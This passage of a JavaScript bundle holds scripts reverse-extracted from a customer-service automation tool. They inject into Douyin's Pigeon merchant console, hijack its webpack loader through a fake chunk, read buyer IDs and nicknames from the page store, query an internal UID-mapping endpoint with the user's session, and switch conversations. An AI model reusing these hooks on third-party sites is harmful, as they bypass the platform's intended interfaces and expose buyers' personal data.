    return String(v.id || v.buyerAndServiceEntityId || v.userId || v.uid || v.value || "");
  }

  function splitKey(raw) {
    const s = asKey(raw);
    const [buyerId, serviceEntityId = ""] = s.split(":");
    return { buyerId, serviceEntityId };
  }

  const req = getReq();
  const store = req(653005);

  function getBuyerMap() {
    return safe(() => store._2(s => s.buyerMap));
  }

  function getTalkerMap() {
    return safe(() => store._2(s => s.talkerMap));
  }

  function convWaitState(id) {
    try {
      const bm = getBuyerMap();
      const ci = safe(() => store._2(s => s.conversationsInfo));
      const info = safe(() => bm && bm.getInfoByNewId(id), null) || {};
      const convId = info.conversationId || "";
      const map = ci && ci.conversationMap;
      const conv = (map && convId && typeof map.get === "function") ? map.get(convId) : null;
      const cd = safe(() => conv && conv.countdown, undefined);
      const mute = safe(() => conv && conv.isMute, false);
      return { countdown: cd === true || cd === "true", mute: mute === true };
    } catch (e) {
      return { countdown: false, mute: false };
    }
  }

  function getFirstRaw() {
    const bm = getBuyerMap();
    const ci = safe(() => store._2(s => s.conversationsInfo));
    const cc = (ci && ci.currentConversation) || null;
    let raw = "";
    // 1) 老版字段:第一个待回复 / 超三分钟待回复
    raw = asKey(safe(() => bm && bm.waitReplyBuyers && bm.waitReplyBuyers[0], ""));
    if (raw) return raw;
    raw = asKey(safe(() => bm && bm.overThreeBuyers && bm.overThreeBuyers[0], ""));
    if (raw) return raw;
    // 2) 新版字段:页面自己维护的“等待回复会话”(每项带 buyerAndServiceEntityId)
    const tw = safe(() => ci && ci.top2WaitingConversations, null);
    if (tw && tw.length) {
      raw = asKey(safe(() => (tw[0] || {}).buyerAndServiceEntityId || (tw[0] || {}).buyerId || (tw[0] || {}).id, ""));
      if (raw) return raw;
    }
    // 3) 新版兜底:会话列表里挑第一个“倒计时中(待回复)且未静音”的
    const sb = safe(() => bm && bm.servicingBuyers, null);
    if (sb && sb.length) {
      for (let i = 0; i < sb.length; i++) {
        const id = asKey(sb[i]);
        if (!id) continue;
        const st = convWaitState(id);
        if (st.countdown && !st.mute) return id;
      }
    }
    // 4) 最后才退回当前会话
    const cands = [
      safe(() => bm && bm.currentTalkingBuyerId),
      safe(() => cc && cc.buyerId),
      safe(() => cc && cc.securityPigeonUid),
      safe(() => cc && cc.id),
      safe(() => cc && cc.currentTalkId)
    ];
    for (let i = 0; i < cands.length; i++) {
      raw = asKey(cands[i]);
      if (raw) return raw;
    }
    return "";
  }

  function readBuyerName(raw) {
    const { buyerId, serviceEntityId } = splitKey(raw);
    const tm = getTalkerMap();
    const bm = getBuyerMap();

    const info =
      safe(() => tm?.getBuyerInfo?.(buyerId, "buyer", undefined, serviceEntityId || undefined)) ||
      safe(() => tm?.getBuyerInfo?.(buyerId, "buyer")) ||
      safe(() => bm?.getInfoByNewId?.(raw)) ||
      safe(() => bm?.getInfoByBuyerAndServiceEntityId?.(buyerId, serviceEntityId || undefined)) ||
      safe(() => bm?.getInfo?.(buyerId, serviceEntityId || undefined));

    const name =
      info?.name ||
      info?.nickName ||
      info?.nickname ||
      info?.displayName ||
      info?.buyerName ||
      info?.userName ||
      "";

    return { buyerId, name };
  }

  function format() {
    const raw = getFirstRaw();
    if (!raw) return "";
    const { buyerId, name } = readBuyerName(raw);
    return `${buyerId}::${name || ""}`;
  }

  window.getCurrentBuyerUid = () => asKey(getFirstRaw());
  window.__zkAqbDiag = function () {
    const bm = getBuyerMap();
    const ci = safe(() => store._2(s => s.conversationsInfo));
    const out = [];
    out.push("waitReply=" + safe(() => (bm && bm.waitReplyBuyers || []).length, -1));
    out.push("overThree=" + safe(() => (bm && bm.overThreeBuyers || []).length, -1));
    out.push("top2=" + safe(() => (ci && ci.top2WaitingConversations || []).length, -1));
    out.push("servicing=" + safe(() => (bm && bm.servicingBuyers || []).length, -1));
    out.push("currentTalking=" + asKey(safe(() => bm && bm.currentTalkingBuyerId, "")));
    out.push("convId=" + asKey(safe(() => ci && ci.currentConversation && ci.currentConversation.id, "")));
    out.push("pick=" + asKey(getFirstRaw()));
    return out.join("; ");
  };
  window.getFirstNoReplyId = format;
  window.getFirstNoReplyInfo = format;

  window.getFirstNoReplyInfoAsync = async function (timeoutMs = 2000) {
    const raw = getFirstRaw();
    if (!raw) return "";

    const { buyerId, serviceEntityId } = splitKey(raw);
    const tm = getTalkerMap();

    safe(() => tm?.fetchBuyerInfo?.(buyerId));
    safe(() => tm?.getBuyerInfo?.(buyerId, "buyer", undefined, serviceEntityId || undefined));

    const start = Date.now();
    while (Date.now() - start < timeoutMs) {
      const { name } = readBuyerName(raw);
      if (name) return `${buyerId}::${name}`;
      await sleep(100);
    }

    return `${buyerId}::`;
  };

  console.log("[Pigeon] 已挂载：getFirstNoReplyId() / getFirstNoReplyInfo() / getFirstNoReplyInfoAsync()");
})();
    },
    function () {
      // douyin/061-window..js (origin: 061-window..js, 2487 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 061-window..js (2487 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
window.getImSecurityUid = function (firstAqb, orderId) {
  if (!firstAqb) {
    return Promise.reject(new Error("第一个 AQB 不能为空"));
  }

  if (!orderId) {
    return Promise.reject(new Error("订单号不能为空"));
  }

  const url = new URL(
    "https://pigeon.jinritemai.com/backstage/queryOriginUid"
  );

  url.searchParams.set("user_id", String(firstAqb));
  url.searchParams.set("from_order", String(orderId));
  url.searchParams.set("biz_type", "4");
  url.searchParams.set("PIGEON_BIZ_TYPE", "2");
  url.searchParams.set("_pms", "1");
  url.searchParams.set("device_platform", "web");
  url.searchParams.set("FUSION", "true");

  return new Promise((resolve, reject) => {
    const xhr = new XMLHttpRequest();

    xhr.open("GET", url.href, true);
    xhr.withCredentials = true;
    xhr.setRequestHeader(
      "Accept",
      "application/json, text/plain, */*"
    );

    xhr.onload = () => {
      let result;

      try {
        result = JSON.parse(xhr.responseText);
      } catch {
        reject(new Error("接口返回的不是 JSON"));
        return;
      }

      console.log("queryOriginUid 完整返回：", result);

      if (xhr.status < 200 || xhr.status >= 300) {
        reject(new Error(result?.msg || `HTTP ${xhr.status}`));
        return;
      }

      const securityUid = result?.data?.security_user_id;
      const serviceEntityId =
        result?.data?.ext?.service_entity_id ??
        result?.data?.ext?.serviceEntityId;

      if (!securityUid) {
        reject(
          new Error(
            result?.msg ||
            "接口没有返回 data.security_user_id；第一个 AQB 可能不支持直接映射"
          )
        );
        return;
      }

      resolve({
        securityUid,
        serviceEntityId,
        raw: result
      });
    };

    xhr.onerror = () => {
      reject(new Error("queryOriginUid 网络请求失败"));
    };

    xhr.send();
  });
};

window.openBuyerFromFirstAqb = async function (firstAqb, orderId) {
  const mapped = await getImSecurityUid(firstAqb, orderId);

  const channel = window.Garfish?.channel;

  if (!channel || typeof channel.emit !== "function") {
    throw new Error("没有找到 Garfish.channel");
  }

  channel.emit("openConversation", {
    user_id: String(firstAqb),
    securityUid: String(mapped.securityUid),
    ...(mapped.serviceEntityId != null && {
      serviceEntityId: mapped.serviceEntityId
    })
  });

  console.log("已发送无刷新会话切换：", mapped);
  return mapped;
};
    },
    function () {
      // douyin/062-window..js (origin: 062-window..js, 5254 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 062-window..js (5254 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkDdPositionQueue;if(!q||typeof q.next!='function'||q.__domCountdownInstalled)return;q.__domCountdownInstalled=true;var orig=q.next.bind(q);function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function Sec(v){var s=T(v).split(' ').join('');if(s==='刚刚')return 0;var rest=s,days=0,hours=0,mins=0,secs=0,hit=false,m;m=rest.match(/^([0-9]+)天/);if(m){days=+m[1];rest=rest.slice(m[0].length);hit=true;}m=rest.match(/^([0-9]+)(小时|时)/);if(m){hours=+m[1];rest=rest.slice(m[0].length);hit=true;}m=rest.match(/^([0-9]+)(分钟|分)/);if(m){mins=+m[1];rest=rest.slice(m[0].length);hit=true;}m=rest.match(/^([0-9]+)秒/);if(m){secs=+m[1];rest=rest.slice(m[0].length);hit=true;}if(!hit||rest!=='')return null;return days*86400+hours*3600+mins*60+secs;}function Wait(card){var e=card.querySelector('.FDBMBK87T0SHSZ_4swP6');if(e){var x=N(e.innerText||e.textContent);if(Sec(x)!==null)return x;}var ns=card.querySelectorAll('div,span'),best='';for(var i=0;i<ns.length;i++){var t=N(ns[i].innerText||ns[i].textContent);if(t&&t.length<=20&&Sec(t)!==null&&(!best||t.length<best.length))best=t;}return best;}function Name(card,wait){var full=N(card.innerText||card.textContent),p=wait?full.indexOf(wait):-1;if(p>0){var x=full.slice(0,p).trim();if(x.length>100)x=x.slice(-100).trim();if(x)return x;}return '';}function IN(info){return N(info&&(info.name||info.nickName||info.nickname||info.displayName||info.buyerName||info.userName||info.nick));}function GetInfo(bm,raw){if(!raw)return {};var p=T(raw).split(':'),b=p[0]||'',s=p[1]||'';try{var x=bm&&bm.getInfoByNewId&&bm.getInfoByNewId(raw);if(x)return x;}catch(e){}try{var y=bm&&bm.getInfoByBuyerAndServiceEntityId&&bm.getInfoByBuyerAndServiceEntityId(b,s||undefined);if(y)return y;}catch(e){}try{var z=bm&&bm.getInfo&&bm.getInfo(b,s||undefined);if(z)return z;}catch(e){}return {};}function Mid(ci,cid,conv){var last=conv&&(conv.lastMessage||conv.lastMsg||conv.last_message)||{};var id=T(last.serverId||last.server_id||last.msgId||last.msg_id||last.messageId||last.message_id||last.imMsgId||last.im_msg_id||last.id||last.createTime||last.create_time);if(id)return id;try{var bag=ci&&ci.messagesByConversationId,item=bag&&(typeof bag.get==='function'?bag.get(cid):bag[cid]),list=item&&(item.sortedMessages||item.visibleMessages||item.messages||item.list||item.messageList)||[];if(list.length){var m=list[list.length-1]||{};return T(m.serverId||m.server_id||m.msgId||m.msg_id||m.messageId||m.message_id||m.imMsgId||m.im_msg_id||m.id||m.createTime||m.create_time);}}catch(e){}return '';}q.next=function(){try{var req=window.__pigeonWebpackRequire;if(!req)return orig();var store=req(653005),st=store&&store._2(function(s){return s;}),ci=st&&st.conversationsInfo,bm=st&&st.buyerMap,tm=st&&st.talkerMap,conv=ci&&ci.currentConversation;if(!ci||!bm)return orig();var cards=Array.prototype.slice.call(document.querySelectorAll('div[data-qa-id=qa-conversation-chat-item]'));if(!cards.length)return orig();var servicing=bm.servicingBuyers||[],curBuyer=T(conv&&conv.buyerId||bm.currentTalkingBuyerId),curConv=T(conv&&(conv.id||conv.currentTalkId)),curInfo=GetInfo(bm,curBuyer),curName=IN(curInfo);if(!curName){try{var ti=tm&&tm.getBuyerInfo&&tm.getBuyerInfo(curBuyer,'buyer');curName=IN(ti);}catch(e){}}if(!curName){var ce=conv&&conv.lastMessage&&conv.lastMessage.ext||{};curName=N(conv&&(conv.name||conv.nickName||conv.nickname||conv.buyerName)||ce.nickname||ce.uname);}var filtered=new Set();try{var saved=JSON.parse(sessionStorage.getItem('zk_dd_filtered_msg_ids')||'[]');if(Array.isArray(saved))filtered=new Set(saved);}catch(e){}var rows=[];cards.forEach(function(card,index){var waitText=Wait(card),waitSec=Sec(waitText);if(waitSec===null)return;var full=N(card.innerText||card.textContent),domName=Name(card,waitText),raw=T(servicing[index]),isCur=!!(curBuyer&&raw===curBuyer),mapping=raw?'servicingBuyers[index]':'';if(curName&&full.indexOf(curName)>=0)isCur=true;if(isCur&&curBuyer){raw=curBuyer;mapping='currentConversation';}var info=GetInfo(bm,raw),name=IN(info)||domName;if(isCur&&curName)name=curName;var convId=T(isCur&&curConv?curConv:info.conversationId||(info.conversation&&info.conversation.id)||raw),cm=ci.conversationMap&&(typeof ci.conversationMap.get==='function'?ci.conversationMap.get(convId):ci.conversationMap[convId]),msgId=Mid(ci,convId,cm),key=(convId||raw||'dom-index-'+index)+'::'+(msgId||'__pending__');rows.push({raw:raw,buyerId:T(raw).split(':')[0],convId:convId,msgId:msgId,key:key,waitTime:waitSec,waitText:waitText,name:name,filtered:filtered.has(key),domIndex:index,fromEnd:cards.length-1-index,mapping:mapping||'unmapped',source:'domCountdown'});});rows.sort(function(a,b){return b.waitTime-a.waitTime||a.domIndex-b.domIndex;});var next=null;for(var i=0;i<rows.length;i++){if(!rows[i].filtered){next=rows[i];break;}}return {ok:!!next,reason:rows.length?(next?'domCountdown':'all_filtered'):'no_waiting',selector:'div[data-qa-id=qa-conversation-chat-item]',index:next?next.domIndex:-1,fromEnd:next?next.fromEnd:-1,count:rows.length,filteredCount:filtered.size,row:next,rows:rows};}catch(e){return {ok:false,reason:String(e&&e.message||e),selector:'',index:-1,fromEnd:-1,count:0,filteredCount:0,row:null,rows:[]};}};})()
    },
    function () {
      // douyin/063-window..js (origin: 063-window..js, 2517 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 063-window..js (2517 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkDdPositionQueue;if(!q||typeof q.next!='function'||q.__top2DirectInstalled)return;q.__top2DirectInstalled=true;var orig=q.next.bind(q);function T(v){return v===undefined||v===null?'':String(v);}q.next=function(){try{var req=window.__pigeonWebpackRequire;if(!req)return orig();var store=req(653005),st=store&&store._2(function(s){return s;}),ci=st&&st.conversationsInfo,bm=st&&st.buyerMap,tm=st&&st.talkerMap;if(!ci||!bm)return orig();var top=ci.top2WaitingConversations||[];if(!top.length)return orig();var filtered=new Set();try{filtered=new Set(JSON.parse(sessionStorage.getItem('zk_dd_filtered_msg_ids')||'[]'));}catch(e){}var cards=Array.from(document.querySelectorAll('div[data-qa-id="qa-conversation-chat-item"]')),rows=[];top.forEach(function(v){var raw=T(v&&(v.buyerAndServiceEntityId||v.buyerId||v.id)),info=null;try{info=bm.getInfoByNewId&&bm.getInfoByNewId(raw);}catch(e){}info=info||{};var convId=T(v&&v.id||info.conversationId||raw),last=v&&v.lastMessage||{},ext=last.ext||{},buyerId=T((v&&v.buyerId)||info.id||raw.split(':')[0]),senderRole=T(ext.sender_role||last.senderRole),bizRole=T(ext['s:sender_biz_role']||ext.biz_role).toLowerCase(),fromBuyer=T(last.sender)===buyerId||senderRole==='1'||bizRole==='buyer'||!last.sender,msgId=T(last.serverId||last.server_id||last.msgId||last.msg_id||last.messageId||last.message_id||last.id||last.createTime||''),key=convId+'::'+msgId;if(!fromBuyer||!msgId)return;var name='';try{var ti=tm&&tm.getBuyerInfo&&tm.getBuyerInfo(buyerId,'buyer');name=T(ti&&(ti.name||ti.nickName||ti.nickname)||ext.nickname||ext.uname||info.name||'');}catch(e){}var di=-1;if(name){for(var i=0;i<cards.length;i++){if(T(cards[i].innerText||cards[i].textContent).indexOf(name)>=0){di=i;break;}}}rows.push({raw:raw,buyerId:buyerId,convId:convId,msgId:msgId,key:key,waitTime:Number(v&&v.countdownTime||last.createTime||0),name:name,filtered:filtered.has(key),domIndex:di,fromEnd:di>=0?cards.length-1-di:-1,source:'top2WaitingConversations'});});rows.sort(function(a,b){return a.waitTime-b.waitTime;});var next=null;for(var i=0;i<rows.length;i++){if(!rows[i].filtered){next=rows[i];break;}}return {ok:!!next,reason:rows.length?'top2WaitingConversations':'no_buyer_message',selector:'div[data-qa-id="qa-conversation-chat-item"]',index:next?next.domIndex:-1,fromEnd:next?next.fromEnd:-1,count:rows.length,filteredCount:filtered.size,row:next,rows:rows};}catch(e){return {ok:false,reason:String(e&&e.message||e),selector:'',index:-1,count:0,row:null,rows:[]};}};})()
    },
    function () {
      // douyin/064-window..js (origin: 064-window..js, 2381 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 064-window..js (2381 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkDdPositionQueue;if(!q||typeof q.next!='function'||q.__allCountdownInstalled)return;q.__allCountdownInstalled=true;var orig=q.next.bind(q);function T(v){return v===undefined||v===null?'':String(v);}q.next=function(){try{var req=window.__pigeonWebpackRequire;if(!req)return orig();var store=req(653005),st=store&&store._2(function(s){return s;}),ci=st&&st.conversationsInfo,bm=st&&st.buyerMap,tm=st&&st.talkerMap;if(!ci||!bm)return orig();var top=ci.top2WaitingConversations||[];if(!top.length)return orig();var filtered=new Set();try{filtered=new Set(JSON.parse(sessionStorage.getItem('zk_dd_filtered_msg_ids')||'[]'));}catch(e){}var cards=Array.from(document.querySelectorAll('div[data-qa-id="qa-conversation-chat-item"]')),rows=[];top.forEach(function(v){var raw=T(v&&(v.buyerAndServiceEntityId||v.buyerId||v.id)),info=null;try{info=bm.getInfoByNewId&&bm.getInfoByNewId(raw);}catch(e){}info=info||{};var convId=T(v&&v.id||info.conversationId||raw),last=v&&v.lastMessage||{},ext=last.ext||{},buyerId=T((v&&v.buyerId)||info.id||raw.split(':')[0]),msgId=T(last.serverId||last.server_id||last.msgId||last.msg_id||last.messageId||last.message_id||last.id||last.createTime||''),key=convId+'::'+(msgId||T(v&&v.countdownTime)),name='';try{var ti=tm&&tm.getBuyerInfo&&tm.getBuyerInfo(buyerId,'buyer');name=T(ti&&(ti.name||ti.nickName||ti.nickname)||ext.nickname||ext.uname||info.name||'');}catch(e){}rows.push({raw:raw,buyerId:buyerId,convId:convId,msgId:msgId,key:key,waitTime:Number(v&&v.countdownTime||last.createTime||0),name:name,content:T(last.content),filtered:filtered.has(key),domIndex:-1,fromEnd:-1,source:'allCountdown'});});rows.sort(function(a,b){return a.waitTime-b.waitTime;});var used={},next=null;rows.forEach(function(row){if(row.name){for(var i=0;i<cards.length;i++){if(!used[i]&&T(cards[i].innerText||cards[i].textContent).indexOf(row.name)>=0){row.domIndex=i;row.fromEnd=cards.length-1-i;used[i]=1;break;}}}});for(var i=0;i<rows.length;i++){if(!rows[i].filtered){next=rows[i];break;}}return {ok:!!next,reason:rows.length?'allCountdown':'no_waiting',selector:'div[data-qa-id="qa-conversation-chat-item"]',index:next?next.domIndex:-1,fromEnd:next?next.fromEnd:-1,count:rows.length,filteredCount:filtered.size,row:next,rows:rows};}catch(e){return {ok:false,reason:String(e&&e.message||e),selector:'',index:-1,count:0,row:null,rows:[]};}};})()
    },
    function () {
      // douyin/065-window..js (origin: 065-window..js, 1548 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 065-window..js (1548 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkDdPositionQueue;if(!q||typeof q.next!='function'||q.__strictWaitingInstalled)return;q.__strictWaitingInstalled=true;var orig=q.next.bind(q);function T(v){return v===undefined||v===null?'':String(v);}q.next=function(){try{var req=window.__pigeonWebpackRequire;if(!req)return {ok:false,reason:'req_missing',selector:'',index:-1,count:0,row:null,rows:[]};var store=req(653005);if(!store||typeof store._2!='function')return {ok:false,reason:'store_missing',selector:'',index:-1,count:0,row:null,rows:[]};var st=store._2(function(s){return s;}),ci=st&&st.conversationsInfo,bm=st&&st.buyerMap;if(!ci||!bm)return {ok:false,reason:'state_missing',selector:'',index:-1,count:0,row:null,rows:[]};var wait=bm.waitReplyBuyers||[],over=bm.overThreeBuyers||[],top=ci.top2WaitingConversations||[];if(!wait.length&&!over.length&&!top.length)return {ok:false,reason:'no_waiting',selector:'',index:-1,count:0,row:null,rows:[]};var r=orig();if(wait.length||over.length)return r;var allowed={};top.forEach(function(v){var x=v&&(v.buyerAndServiceEntityId||v.buyerId||v.id)||v,k=T(x);if(k)allowed[k]=1;});var rows=(r.rows||[]).filter(function(x){return allowed[x.raw]||allowed[x.buyerId];}),next=null;for(var i=0;i<rows.length;i++){if(!rows[i].filtered&&rows[i].domIndex>=0){next=rows[i];break;}}return Object.assign({},r,{ok:!!next,index:next?next.domIndex:-1,fromEnd:next?next.fromEnd:-1,count:rows.length,row:next,rows:rows});}catch(e){return {ok:false,reason:String(e&&e.message||e),selector:'',index:-1,count:0,row:null,rows:[]};}};})()
    },
    function () {
      // douyin/066-window..js (origin: 066-window..js, 1632 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 066-window..js (1632 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkDdPositionQueue;if(!q||typeof q.next!='function'||q.__currentWaitingInstalled)return;q.__currentWaitingInstalled=true;var orig=q.next.bind(q);function T(v){return v===undefined||v===null?'':String(v);}q.next=function(){try{var req=window.__pigeonWebpackRequire;if(req){var store=req(653005),st=store&&store._2(function(s){return s;}),ci=st&&st.conversationsInfo,bm=st&&st.buyerMap,conv=ci&&ci.currentConversation;if(ci&&bm&&conv){var convId=T(conv.id||conv.currentTalkId),buyerId=T(conv.buyerId||bm.currentTalkingBuyerId),last=conv.lastMessage||{},ext=last.ext||{},senderRole=T(ext.sender_role||last.senderRole),bizRole=T(ext['s:sender_biz_role']||ext.biz_role).toLowerCase(),fromBuyer=T(last.sender)===buyerId||senderRole==='1'||bizRole==='buyer',msgId=T(last.serverId||last.server_id||last.msgId||last.msg_id||last.messageId||last.message_id||last.id||last.createTime||''),key=convId+'::'+msgId,filtered=new Set();try{filtered=new Set(JSON.parse(sessionStorage.getItem('zk_dd_filtered_msg_ids')||'[]'));}catch(e){}if(fromBuyer&&msgId&&!filtered.has(key)){var name=T(ext.nickname||ext.uname||''),row={raw:buyerId,buyerId:buyerId,convId:convId,msgId:msgId,key:key,waitTime:Number(conv.countdownTime||last.createTime||0),name:name,filtered:false,domIndex:-1,fromEnd:-1,source:'currentConversation'};return {ok:true,reason:'currentConversation',selector:'div[data-qa-id="qa-conversation-chat-item"]',index:-1,fromEnd:-1,count:1,filteredCount:filtered.size,row:row,rows:[row]};}}}return orig();}catch(e){return {ok:false,reason:String(e&&e.message||e),selector:'',index:-1,count:0,row:null,rows:[]};}};})()
    },
    function () {
      // douyin/067-window..js (origin: 067-window..js, 4572 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 067-window..js (4572 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var SK='zk_dd_filtered_msg_ids',S=['div[data-qa-id="qa-conversation-chat-item"]','div.UtAWeM3wCJF7BmL8eBuA','div.yn6Ie9NckLMCKD4TskHx','div.timerParticular-XjA0_t','div.FDBMBK87T0SHSZ_4swP6'];function R(){try{if(window.__pigeonWebpackRequire&&window.__pigeonWebpackRequire(653005))return window.__pigeonWebpackRequire;}catch(e){}for(var i=0;i<Object.keys(window).length;i++){var k=Object.keys(window)[i],c;try{c=window[k];}catch(e){continue;}if(!Array.isArray(c)||typeof c.push!='function')continue;var r=null;try{c.push([['zk_pos_'+Date.now()+'_'+i],{},function(x){r=x;}]);}catch(e){}if(typeof r=='function'){try{if(r(653005)){window.__pigeonWebpackRequire=r;return r;}}catch(e){}}}return null;}function T(v){return v===undefined||v===null?'':String(v);}function L(){try{return new Set(JSON.parse(sessionStorage.getItem(SK)||'[]'));}catch(e){return new Set();}}var F=L();function V(){try{sessionStorage.setItem(SK,JSON.stringify(Array.from(F).slice(-500)));}catch(e){}}function G(){var req=R();if(!req)return null;var st=req(653005);if(!st||typeof st._2!='function')return null;try{var act=st.Kw||(st.default&&st.default.Kw);if(typeof act=='function'){act(function(s){return s.conversationsInfo.conversationListConfig.setSortType('wait');});act(function(s){return s.conversationsInfo.conversationListConfig.setOrderType('asc');});}}catch(e){}return st;}function Mid(ci,cid){try{var b=ci.messagesByConversationId,p=b&&(typeof b.get=='function'?b.get(cid):b[cid]),a=p&&(p.sortedMessages||p.messages||p.list||[]),m=a&&a.length?a[a.length-1]:null;if(!m)return '';return T(m.serverId||m.server_id||m.msgId||m.msg_id||m.messageId||m.message_id||m.imMsgId||m.im_msg_id||m.id||m.createTime||m.create_time);}catch(e){return '';}}function B(){var store=G();if(!store)return {ok:false,reason:'store_missing',selector:'',index:-1};var st=store._2(function(s){return s;}),ci=st&&st.conversationsInfo,bm=st&&st.buyerMap;if(!ci||!bm)return {ok:false,reason:'state_missing',selector:'',index:-1};var cards=[],sel='';for(var j=0;j<S.length;j++){var cs=Array.from(document.querySelectorAll(S[j]));if(cs.length){cards=cs;sel=S[j];break;}}if(!cards.length)return {ok:false,reason:'cards_missing',selector:'',index:-1};var raws=[],seen={};function add(list){(list||[]).forEach(function(v){var x=T(v);if(x&&!seen[x]){seen[x]=1;raws.push(x);}});}add(bm.overThreeBuyers);add(bm.waitReplyBuyers);if(!raws.length)add(bm.servicingBuyers);var txt=cards.map(function(e){return T(e.innerText||e.textContent).replace(/\s+/g,' ').trim();}),used={};var rows=raws.map(function(raw){var ps=T(raw).split(':'),buyerId=ps[0]||'',serviceEntityId=ps[1]||'',info=null;try{info=bm.getInfoByNewId&&bm.getInfoByNewId(raw);}catch(e){}info=info||{};var cid=T(info.conversationId||(info.conversation&&info.conversation.id)||raw),conv=ci.conversationMap&&ci.conversationMap.get(cid),mid=Mid(ci,cid),key=cid+'::'+mid,wt=Number(conv&&conv.countdownTime)||Number(conv&&conv.lastMessage&&conv.lastMessage.createTime)||Number(info.lastMessage&&info.lastMessage.createTime)||0,name=T(info.name||info.nickName||info.nickname||info.displayName||info.buyerName||info.userName),di=-1;if(name){for(var q=0;q<txt.length;q++){if(!used[q]&&txt[q].indexOf(name)>=0){di=q;used[q]=1;break;}}}return {raw:raw,buyerId:buyerId,serviceEntityId:serviceEntityId,convId:cid,msgId:mid,key:key,waitTime:wt,name:name,filtered:!!mid&&F.has(key),domIndex:di,fromEnd:di>=0?cards.length-1-di:-1};}).filter(Boolean).sort(function(a,b){var x=a.waitTime>0?a.waitTime:Number.MAX_SAFE_INTEGER,y=b.waitTime>0?b.waitTime:Number.MAX_SAFE_INTEGER;return x-y;}),next=null;for(var z=0;z<rows.length;z++){if(!rows[z].filtered&&rows[z].domIndex>=0){next=rows[z];break;}}return {ok:!!next,selector:sel,index:next?next.domIndex:-1,fromEnd:next?next.fromEnd:-1,count:rows.length,filteredCount:F.size,row:next,rows:rows};}function M(){var store=G();if(!store)return {ok:false,reason:'store_missing'};var st=store._2(function(s){return s;}),ci=st&&st.conversationsInfo,conv=ci&&ci.currentConversation,cid=T(conv&&(conv.id||conv.currentTalkId)),mid=Mid(ci,cid),key=cid+'::'+mid;if(!cid||!mid)return {ok:false,convId:cid,msgId:mid};F.add(key);V();return {ok:true,convId:cid,msgId:mid,key:key};}function C(){F=new Set();V();return {ok:true};}function Cur(){var store=G();if(!store)return '';var st=store._2(function(s){return s;}),ci=st&&st.conversationsInfo,bm=st&&st.buyerMap,conv=ci&&ci.currentConversation;return T(conv&&conv.buyerId||bm&&bm.currentTalkingBuyerId||'');}window.__zkDdPositionQueue={next:B,markCurrent:M,clear:C,current:Cur};return B();})()
    },
    function () {
      // douyin/068-window..js (origin: 068-window..js, 880 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 068-window..js (880 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkDdPositionQueue;if(!q||typeof q.next!='function'||q.__positionFallbackInstalled)return;q.__positionFallbackInstalled=true;var orig=q.next.bind(q);q.next=function(){var r=orig();if(r.ok||!r.selector||!r.rows||!r.rows.length)return r;var cards=Array.from(document.querySelectorAll(r.selector));if(cards.length!=r.rows.length)return r;var used={};r.rows.forEach(function(x){if(x.domIndex>=0&&x.domIndex<cards.length)used[x.domIndex]=1;});var cursor=0;r.rows.forEach(function(x){if(x.domIndex<0){while(used[cursor])cursor++;if(cursor<cards.length){x.domIndex=cursor;x.fromEnd=cards.length-1-cursor;used[cursor]=1;cursor++;}}});var next=null;for(var i=0;i<r.rows.length;i++){if(!r.rows[i].filtered&&r.rows[i].domIndex>=0){next=r.rows[i];break;}}return Object.assign({},r,{ok:!!next,index:next?next.domIndex:-1,fromEnd:next?next.fromEnd:-1,row:next});};})()
    },
    function () {
      // douyin/071-window..js (origin: 071-window..js, 1232 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 071-window..js (1232 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var req=window.__pigeonWebpackRequire;if(!req)return JSON.stringify({ok:false,reason:'req_missing'});var store=req(653005);if(!store||typeof store.Kw!='function')return JSON.stringify({ok:false,reason:'store_missing'});var raw='@目标',cid='@会话ID',parts=cid.split(':'),buyer=parts[0]||raw,service=parts[1]||'',before=store._2(function(s){return s.buyerMap.currentTalkingBuyerAndServiceEntityId||s.buyerMap.currentTalkingBuyerId||'';});store.Kw(function(s){s.buyerMap.setCurrentTalkingBuyerByNewId(raw);});var after=store._2(function(s){return s.buyerMap.currentTalkingBuyerAndServiceEntityId||s.buyerMap.currentTalkingBuyerId||'';});if(String(after).indexOf(raw)<0&&service){store.Kw(function(s){s.buyerMap.setCurrentTalkingBuyer(buyer,service);});after=store._2(function(s){return s.buyerMap.currentTalkingBuyerAndServiceEntityId||s.buyerMap.currentTalkingBuyerId||'';});}var conv=store._2(function(s){var c=s.conversationsInfo&&s.conversationsInfo.currentConversation;return c&&(c.id||c.currentTalkId)||'';});return JSON.stringify({ok:String(after).indexOf(raw)>=0||conv===cid,before:before,after:after,conv:conv,requested:raw,target:cid});}catch(e){return JSON.stringify({ok:false,error:String(e&&e.stack||e)});}})()
